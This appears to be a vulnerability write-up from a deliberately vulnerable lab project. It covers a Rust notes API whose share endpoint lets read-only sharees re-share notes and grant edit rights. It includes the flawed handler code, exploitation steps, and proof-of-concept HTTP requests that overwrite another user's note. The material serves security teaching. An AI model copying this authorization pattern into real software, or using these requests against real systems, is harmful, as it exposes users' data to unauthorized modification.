# V06 — Broken Object Property Level Authorization (Share Escalation)

## Metadata

| Field              | Value                                        |
|--------------------|----------------------------------------------|
| **ID**             | V06                                          |
| **Title**          | Broken Object Property Level Authorization — Share Privilege Escalation |
| **OWASP Mapping**  | API3:2023 — Broken Object Property Level Authorization (API1 variant) |
| **Affected Endpoint(s)** | `POST /notes/{id}/share`              |
| **Severity**       | High (CVSS 8.2)                              |

## Description

The share endpoint allows any user who has **any level** of access to a note (including read-only via a share) to create new shares for that note — and to grant permissions they do not possess themselves. Two flaws compound:

1. **Non-owner can share**: A user with a read-only share on a note can re-share it with other users, even though only the note owner should be able to manage shares.
2. **Permission escalation**: A user with `read` permission can create a share granting `edit` permission to themselves or others, escalating privileges beyond what they were granted.

The handler checks only that the requesting user can *access* the note, not that they are the note's **owner**, and does not validate that the requested permission level is ≤ the caller's own permission.

## Vulnerable Code Pattern

```rust
#[derive(Deserialize)]
pub struct ShareRequest {
    pub user_id: Uuid,
    pub permission: String,  // "read" or "edit"
}

async fn share_note(
    State(pool): State<PgPool>,
    Path(note_id): Path<Uuid>,
    claims: Claims,
    Json(body): Json<ShareRequest>,
) -> Result<StatusCode, AppError> {
    // Check the note exists and the caller can access it (owner OR has a share)
    let note = sqlx::query_as!(
        Note,
        "SELECT n.* FROM notes n
         WHERE n.id = $1
           AND (n.owner_id = $2
                OR EXISTS (
                    SELECT 1 FROM shares s
                    WHERE s.note_id = n.id AND s.user_id = $2
                ))",
        note_id,
        claims.user_id()
    )
    .fetch_optional(&pool)
    .await?
    .ok_or(AppError::NotFound)?;

    // BUG 1: Does NOT check that claims.user_id == note.owner_id
    //         A read-only sharee can create new shares.

    // BUG 2: Does NOT validate body.permission against caller's own permission.
    //         A "read" sharee can grant "edit" to anyone.

    sqlx::query!(
        "INSERT INTO shares (id, note_id, user_id, permission)
         VALUES ($1, $2, $3, $4)",
        Uuid::new_v4(),
        note_id,
        body.user_id,
        body.permission   // attacker-controlled, unchecked
    )
    .execute(&pool)
    .await?;

    Ok(StatusCode::CREATED)
}
```

## Exploitation Steps

1. **Alice** creates a note and shares it with **Bob** as `read`-only.
2. **Bob** (read-only sharee) calls `POST /notes/{alice_note_id}/share` with body `{"user_id": "<eve_uuid>", "permission": "edit"}`.
3. The server accepts it — Bob is an authorized accessor, so the existence check passes, and no owner check blocks him.
4. **Eve** now has `edit` permission on Alice's note, even though Alice never granted it.
5. Bob can also re-share with himself as `edit`: `{"user_id": "<bob_uuid>", "permission": "edit"}` — self-escalation.

## Expected PoC Output

```text
# Bob (read-only sharee) re-shares Alice's note with Eve as editor
POST /notes/alice-note-uuid/share HTTP/1.1
Authorization: Bearer <bob_jwt>
Content-Type: application/json

{
  "user_id": "eve-uuid",
  "permission": "edit"
}

HTTP/1.1 201 Created

# Eve can now edit Alice's note
PUT /notes/alice-note-uuid HTTP/1.1
Authorization: Bearer <eve_jwt>
Content-Type: application/json

{"title": "Hijacked", "body": "Eve was here"}

HTTP/1.1 200 OK
{
  "id": "alice-note-uuid",
  "owner_id": "alice-uuid",
  "title": "Hijacked",
  "body": "Eve was here"
}
```

## Root Cause Analysis

The handler conflates **access** with **ownership**. The SQL query correctly verifies that the caller can *see* the note (owner OR sharee), but the code then proceeds to create a share without verifying:

1. `claims.user_id == note.owner_id` — only the owner should manage shares.
2. `body.permission ≤ caller's permission` — even if non-owner sharing were allowed, the caller should not be able to grant more access than they have.

This is a **property-level** authorization flaw: the `permission` property in the share is writable by users who should not control it, and the *action* of creating a share is available to users who should not have it.

## Impact

- **Confidentiality**: Read-only sharees can propagate access to unauthorized users without the owner's knowledge.
- **Integrity**: Read-only sharees can escalate to edit permission, modifying notes they should only view.
- **Loss of control**: The note owner loses effective control over who can access and modify their data.
- **Chain**: Combined with V01 (BOLA), an attacker who discovers a note ID can share it with themselves as `edit`, bypassing any intended access restrictions.

## Fix Reference

→ See [F06 — Share Permission Fix](../06-fixes/F06-share-permission-fix.md)

## Exploit Script Reference

→ See [`scripts/exploits/e06-share-escalation.sh`](../../scripts/exploits/e06-share-escalation.sh)
